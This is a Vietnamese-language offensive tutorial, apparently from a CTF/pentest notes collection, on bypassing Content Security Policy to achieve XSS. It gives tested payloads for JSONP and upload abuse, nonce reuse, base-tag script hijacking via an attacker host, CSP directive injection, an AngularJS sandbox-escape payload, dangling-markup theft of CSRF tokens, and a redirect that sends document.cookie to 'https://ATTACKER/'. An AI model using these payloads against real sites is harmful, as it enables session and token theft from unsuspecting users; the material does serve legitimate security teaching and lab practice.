# Vượt CSP (Content Security Policy)

CSP là một header (hoặc thẻ `<meta>`) cho trình duyệt biết **những script nào được phép chạy** trên trang. Khi có CSP chặt, bạn chèn được HTML nhưng `<script>alert(1)</script>` hay `<img onerror=...>` đều bị chặn, và Console báo lỗi kiểu `Refused to execute inline script because it violates the following Content Security Policy directive`. Lúc đó lỗi XSS vẫn còn, chỉ là bạn phải tìm **chỗ yếu của chính sách**.

> **Đã chạy thử** trên Chromium 156, CSP đặt bằng thẻ `<meta>`. Cách trình duyệt áp dụng các chỉ thị trong bài này giống hệt khi CSP nằm trong header. Những dòng ghi "chưa thử" là ngoại lệ.

## Mục lục

- [Đọc CSP](#đọc-csp)
- [Bảng chỗ yếu thường gặp](#bảng-chỗ-yếu-thường-gặp)
- [script-src 'self': tìm tệp JavaScript bạn điều khiển](#script-src-self-tìm-tệp-javascript-bạn-điều-khiển)
- [Nonce cố định hoặc thiếu base-uri](#nonce-cố-định-hoặc-thiếu-base-uri)
- [Dữ liệu của bạn nằm trong chính CSP](#dữ-liệu-của-bạn-nằm-trong-chính-csp)
- [Chèn được trước thẻ meta CSP](#chèn-được-trước-thẻ-meta-csp)
- [AngularJS khi CSP chặn eval](#angularjs-khi-csp-chặn-eval)
- [Script bị chặn hoàn toàn: dangling markup](#script-bị-chặn-hoàn-toàn-dangling-markup)
- [Lấy dữ liệu khi CSP chặn kết nối ra ngoài](#lấy-dữ-liệu-khi-csp-chặn-kết-nối-ra-ngoài)

## Đọc CSP

Tìm CSP ở header `Content-Security-Policy` của phản hồi, hoặc thẻ `<meta http-equiv="Content-Security-Policy">` trong `<head>`. Header `Content-Security-Policy-Report-Only` thì **chỉ báo cáo, không chặn gì**, coi như không có CSP.

Một chính sách gồm nhiều chỉ thị, ngăn cách bằng dấu chấm phẩy:

```text
default-src 'self'; script-src 'self' https://cdn.example.com; object-src 'none'; base-uri 'none'
```

| Chỉ thị | Kiểm soát | Khi thiếu thì dùng |
|---|---|---|
| `script-src` | Mọi script | `default-src` |
| `script-src-elem` | Thẻ `<script>` | `script-src` |
| `script-src-attr` | Thuộc tính sự kiện `onerror=...` | `script-src` |
| `connect-src` | `fetch`, `XMLHttpRequest`, `sendBeacon`, WebSocket | `default-src` |
| `img-src` | Ảnh | `default-src` |
| `base-uri` | Thẻ `<base>` | **Không có gì**, tức là cho phép mọi thứ |
| `frame-src`, `object-src` | Iframe, thẻ `<object>` | `default-src` |

Dán chính sách vào [CSP Evaluator](https://csp-evaluator.withgoogle.com/) để thấy ngay chỗ yếu.

## Bảng chỗ yếu thường gặp

| Thấy trong CSP | Hướng khai thác |
|---|---|
| `'unsafe-inline'` trong `script-src` | CSP gần như vô dụng với XSS, payload thường chạy hết |
| `'unsafe-eval'` | `eval`, `Function`, payload AngularJS kiểu thường đều chạy |
| `'self'` | Tìm một URL trên cùng tên miền trả về nội dung bạn điều khiển: tệp tải lên, JSONP |
| `data:`, `https:`, `*` trong `script-src` | Tải script từ `data:` hoặc từ máy bạn |
| Tên miền CDN công cộng (cdnjs, jsdelivr, unpkg...) | Tự nạp thư viện cũ từ chính CDN đó, ví dụ AngularJS |
| `'nonce-...'` không đổi giữa các lần tải trang | Dùng lại nonce đó |
| `'nonce-...'` nhưng thiếu `base-uri` | Chèn `<base>` để cướp các script dùng đường dẫn tương đối |
| Không có `connect-src`, `img-src`, `default-src` | Script bị chặn nhưng gửi dữ liệu ra ngoài thì thoải mái |
| Dữ liệu của bạn được in vào chính header CSP | Tự thêm chỉ thị mới |

## script-src 'self': tìm tệp JavaScript bạn điều khiển

`'self'` cho phép mọi script đến từ cùng origin. Bạn chỉ cần một URL trên tên miền mục tiêu mà nội dung do bạn quyết định.

**Tệp tải lên.** Tải lên một tệp chứa mã JavaScript, rồi trỏ tới nó (đã thử):

```text
<script src="/uploads/x.js"></script>
```

Tệp không nhất thiết có đuôi `.js`. Theo đặc tả Fetch (chưa thử riêng), trình duyệt từ chối chạy script được phục vụ với kiểu `image/*`, `audio/*`, `video/*` hoặc `text/csv`. Khi server gửi kèm `X-Content-Type-Options: nosniff`, kiểu nội dung bắt buộc phải là kiểu JavaScript. Vì vậy tệp `.txt` (kiểu `text/plain`) trên server không có `nosniff` thường dùng được, còn ảnh đại diện thì không. Xem thêm [File Upload](../File-Upload/README.md).

**Endpoint JSONP.** JSONP là kiểu API trả về `tên_hàm({...dữ liệu...})`, trong đó tên hàm lấy từ tham số. Nếu tham số không bị kiểm tra (đã thử):

```text
<script src="/api/jsonp?callback=alert(1)//"></script>
```

Phản hồi trở thành `alert(1)//({...})`: gọi `alert(1)`, phần còn lại thành chú thích. Hãy tìm các tham số tên `callback`, `cb`, `jsonp`, `jsoncallback` trong lịch sử request của Burp.

**Iframe `srcdoc` không giúp vượt CSP:** nội dung `srcdoc` kế thừa CSP của trang cha, nên `<iframe srcdoc="<script>alert(1)</script>">` vẫn bị chặn (đã thử).

## Nonce cố định hoặc thiếu base-uri

Nonce là chuỗi ngẫu nhiên server sinh ra **mỗi lần tải trang**, script nào mang đúng nonce mới được chạy:

```text
Content-Security-Policy: script-src 'nonce-r4nd0m'
<script nonce="r4nd0m" src="app.js"></script>
```

**Nonce không đổi.** Tải trang vài lần. Nếu nonce giống nhau, bạn chỉ việc dùng lại (đã thử):

```text
<script nonce="r4nd0m">alert(1)</script>
```

**Thiếu `base-uri`.** Thẻ `<base href>` đổi gốc của **mọi đường dẫn tương đối** trên trang. Nếu chỗ bạn chèn nằm phía trên một script hợp lệ dùng đường dẫn tương đối, như `<script nonce="..." src="app.js">`, hãy chèn:

```text
<base href="https://ATTACKER/">
```

Script hợp lệ kia sẽ được tải từ `https://ATTACKER/app.js` và vẫn mang nonce đúng, nên được chạy. Trên máy bạn, đặt tệp `app.js` chứa mã cần chạy. Đã thử: cướp thành công khi thiếu `base-uri`, và bị chặn khi CSP có `base-uri 'none'`.

## Dữ liệu của bạn nằm trong chính CSP

Đôi khi một tham số được in vào header CSP, thường là trong `report-uri`:

```text
Content-Security-Policy: script-src 'self'; report-uri /csp-report?token=DỮ_LIỆU
```

Chèn dấu chấm phẩy để thêm chỉ thị mới:

```text
;script-src-elem 'unsafe-inline'
```

`script-src-elem` được ưu tiên hơn `script-src` đối với thẻ `<script>`, nên `<script>alert(1)</script>` chạy được. Thuộc tính sự kiện như `onerror` thì **vẫn bị chặn**, vì chúng thuộc `script-src-attr` (đã thử cả hai). `script-src-elem` có trên Chrome và các bản Firefox mới.

## Chèn được trước thẻ meta CSP

CSP đặt bằng thẻ `<meta>` chỉ có hiệu lực với phần trang **đứng sau nó**. Nếu chỗ bạn chèn nằm trong `<head>`, phía trên thẻ meta (ví dụ trong `<title>`), script của bạn chạy trước khi CSP được áp dụng (đã thử):

```text
</title><script>alert(1)</script>
```

CSP gửi bằng header thì không có kẽ hở này.

## AngularJS khi CSP chặn eval

Nếu trang có AngularJS, hoặc CSP cho phép một CDN có AngularJS để bạn tự nạp, thì biểu thức `{{ }}` vẫn chạy dưới CSP. Nhưng khi CSP không có `'unsafe-eval'`, các payload dùng `constructor` để tạo hàm sẽ thất bại (đã thử, lỗi `EvalError`). Lý do: AngularJS lúc này chạy biểu thức bằng bộ thông dịch riêng, và tạo hàm từ chuỗi bị CSP cấm.

Payload sau không tạo hàm mới nào, chỉ gọi lại hàm có sẵn (đã thử với AngularJS 1.8.3, CSP `script-src 'self'`):

```text
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(1)'>
```

Gửi kèm `#x` ở cuối URL để ô nhập nhận focus. Giải thích từng phần:

- `ng-focus` chạy biểu thức AngularJS khi ô nhập nhận focus, và cho dùng biến `$event`.
- `$event.composedPath()` trả về mảng các phần tử từ ô nhập lên tới gốc, và **phần tử cuối là `window`**.
- Bộ lọc `orderBy` tính biểu thức `'(z=alert)(1)'` với từng phần tử của mảng. Khi tới `window`, `alert` chính là `window.alert`.
- AngularJS chặn gọi hàm trực tiếp trên `window`. Gán `alert` vào biến `z` trước rồi mới gọi giúp lách kiểm tra đó.

Payload cần cửa sổ trình duyệt đang được focus, giống mọi payload dùng `onfocus`. AngularJS bản cũ hơn có payload khác, PortSwigger có lab riêng cho trường hợp này.

## Script bị chặn hoàn toàn: dangling markup

Khi không có cách nào chạy JavaScript nhưng vẫn chèn được HTML, bạn vẫn có thể **lấy trộm phần nội dung đứng sau chỗ chèn**, ví dụ token CSRF. Mẹo là mở một thuộc tính URL mà không đóng nó:

```text
<img src='https://ATTACKER/?d=
```

Trình duyệt coi mọi thứ phía sau, tới dấu `'` kế tiếp trong trang, là một phần của URL ảnh, và gửi nguyên đoạn đó tới máy bạn.

Kết quả kiểm thử với trang có token nằm sau chỗ chèn:

- Đoạn bị "nuốt" **không có ký tự xuống dòng**: máy nhận được `d=</div><form action="/x"><input type="hidden" name="csrf" value="tok123">...`.
- Đoạn bị nuốt **có cả xuống dòng và dấu `<`**: Chrome chặn request (cơ chế chống dangling markup).

Chọn dấu nháy mở sao cho dấu nháy cùng loại kế tiếp nằm **sau** dữ liệu cần lấy. Nếu CSP chặn ảnh từ tên miền lạ (`img-src`), có các biến thể dùng `<a href>`, `<form action>` hoặc `<base target>` kết hợp `window.name`, nhưng chúng cần nạn nhân bấm vào trang (chưa thử, có lab PortSwigger tương ứng).

## Lấy dữ liệu khi CSP chặn kết nối ra ngoài

CSP thường được viết để chặn script, ít khi chặn được mọi đường dữ liệu đi ra. Với CSP `default-src 'self'; script-src 'unsafe-inline'` (đã thử):

| Cách gửi | Kết quả |
|---|---|
| `fetch('https://ATTACKER/?d=...')` | Bị chặn bởi `connect-src` (lấy theo `default-src`) |
| `new Image().src = 'https://ATTACKER/?d=...'` | Bị chặn bởi `img-src` |
| `location = 'https://ATTACKER/?d=' + encodeURIComponent(document.cookie)` | **Vẫn gửi được**, vì CSP không kiểm soát việc chuyển trang |

Chuyển trang làm bot rời khỏi trang hiện tại, nên hãy gom đủ dữ liệu trước rồi mới chuyển. Chi tiết các cách gửi dữ liệu nằm trong [Lấy dữ liệu](Lay-Du-Lieu.md).
